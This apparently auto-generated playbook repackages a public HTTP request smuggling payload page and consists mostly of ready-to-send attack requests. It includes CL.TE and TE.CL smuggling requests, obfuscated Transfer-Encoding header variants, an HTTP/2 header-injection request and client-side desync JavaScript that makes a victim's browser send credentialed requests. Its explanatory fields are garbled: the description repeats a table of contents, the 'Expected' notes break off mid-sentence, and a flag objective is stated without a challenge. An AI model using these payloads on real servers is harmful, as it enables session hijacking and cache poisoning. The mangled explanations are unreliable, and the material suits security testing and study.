# Request Smuggling

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F7C1E6F4989C6A99`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Request Smuggling/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Request%20Smuggling/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology CL.TE Vulnerabilities TE.CL Vulnerabilities TE.TE Vulnerabilities HTTP/2 Request Smuggling Client-Side Desync Labs References

## Concept

Tools Methodology CL.TE Vulnerabilities TE.CL Vulnerabilities TE.TE Vulnerabilities HTTP/2 Request Smuggling Client-Side Desync Labs References

## Objective

Reproduce the documented solution for Request Smuggling and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- CL.TE Vulnerabilities
- CL.TE Vulnerabilities (command 2)
- TE.CL Vulnerabilities
- TE.CL Vulnerabilities (command 2)

## Tools

burpsuite, python

## Phases

### analysis: CL.TE Vulnerabilities

The front-end server uses the Content-Length header and the back-end server uses the Transfer-Encoding header. Example:

```bash
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

### analysis: CL.TE Vulnerabilities (command 2)

The front-end server uses the Content-Length header and the back-end server uses the Transfer-Encoding header. Example:

```bash
POST / HTTP/1.1
Host: domain.example.com
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

### analysis: TE.CL Vulnerabilities

The front-end server uses the Transfer-Encoding header and the back-end server uses the Content-Length header. Example: :warning: To send this request using Burp Repeater, you will first need to go to the Repeater menu and ensure that the "Update Content-Length" option is unchecked.You need to include the trailing sequence \r\n\r\n following the final 0.

```bash
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0
```

### analysis: TE.CL Vulnerabilities (command 2)

The front-end server uses the Transfer-Encoding header and the back-end server uses the Content-Length header. Example: :warning: To send this request using Burp Repeater, you will first need to go to the Repeater menu and ensure that the "Update Content-Length" option is unchecked.You need to include the trailing sequence \r\n\r\n following the final 0.

```bash
POST / HTTP/1.1
Host: domain.example.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/73.0.3683.86
Content-Length: 4
Connection: close
Content-Type: application/x-www-form-urlencoded
Accept-Encoding: gzip, deflate

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1
0
```

### analysis: TE.TE Vulnerabilities

The front-end and back-end servers both support the Transfer-Encoding header, but one of the servers can be induced not to process it by obfuscating the header in some way.

**Expected:** Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding
: chunked

### analysis: HTTP/2 Request Smuggling

HTTP/2 request smuggling can occur if a machine converts your HTTP/2 request to HTTP/1.1, and you can smuggle an invalid content-length header, transfer-encoding header or new lines (CRLF) into the translated request. HTTP/2 request smuggling can also occur in a GET request, if you can hide an HTTP/1.1 request inside an HTTP/2 header

```bash
:method GET
:path /
:authority www.example.com
header ignored\r\n\r\nGET / HTTP/1.1\r\nHost: www.example.com
```

### analysis: Client-Side Desync

On some paths, servers don't expect POST requests, and will treat them as simple GET requests, ignoring the payload, eg: could be treated as two requests when it should only be one. When the backend server responds twice, the frontend server will assume only the first response is related to this request. To exploit this, an attacker can use JavaScript to trigger their victim to send a POST to the vulnerable site: This could be used to: get the vulnerable site to store a victim's credentials some

```bash
POST / HTTP/1.1
Host: www.example.com
Content-Length: 37

GET / HTTP/1.1
Host: www.example.com
```

**Expected:** returns a redirect which is blocked by CORS, and causes the browser to execute the catch block, by going to www.

### analysis: Client-Side Desync (command 2)

On some paths, servers don't expect POST requests, and will treat them as simple GET requests, ignoring the payload, eg: could be treated as two requests when it should only be one. When the backend server responds twice, the frontend server will assume only the first response is related to this request. To exploit this, an attacker can use JavaScript to trigger their victim to send a POST to the vulnerable site: This could be used to: get the vulnerable site to store a victim's credentials some

```javascript
fetch('https://www.example.com/', {method: 'POST', body: "GET / HTTP/1.1\r\nHost: www.example.com", mode: 'no-cors', credentials: 'include'} )
```

**Expected:** returns a redirect which is blocked by CORS, and causes the browser to execute the catch block, by going to www.

### analysis: Client-Side Desync (command 3)

On some paths, servers don't expect POST requests, and will treat them as simple GET requests, ignoring the payload, eg: could be treated as two requests when it should only be one. When the backend server responds twice, the frontend server will assume only the first response is related to this request. To exploit this, an attacker can use JavaScript to trigger their victim to send a POST to the vulnerable site: This could be used to: get the vulnerable site to store a victim's credentials some

```javascript
fetch('https://www.example.com/redirect', {
    method: 'POST',
        body: `HEAD /404/ HTTP/1.1\r\nHost: www.example.com\r\n\r\nGET /x?x=alert(1) HTTP/1.1\r\nX: Y`,
        credentials: 'include',
        mode: 'cors' // throw an error instead of following redirect
}).catch(() => {
        location = 'https://www.example.com/'
})
```

**Expected:** returns a redirect which is blocked by CORS, and causes the browser to execute the catch block, by going to www.

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Request Smuggling/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Request%20Smuggling/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
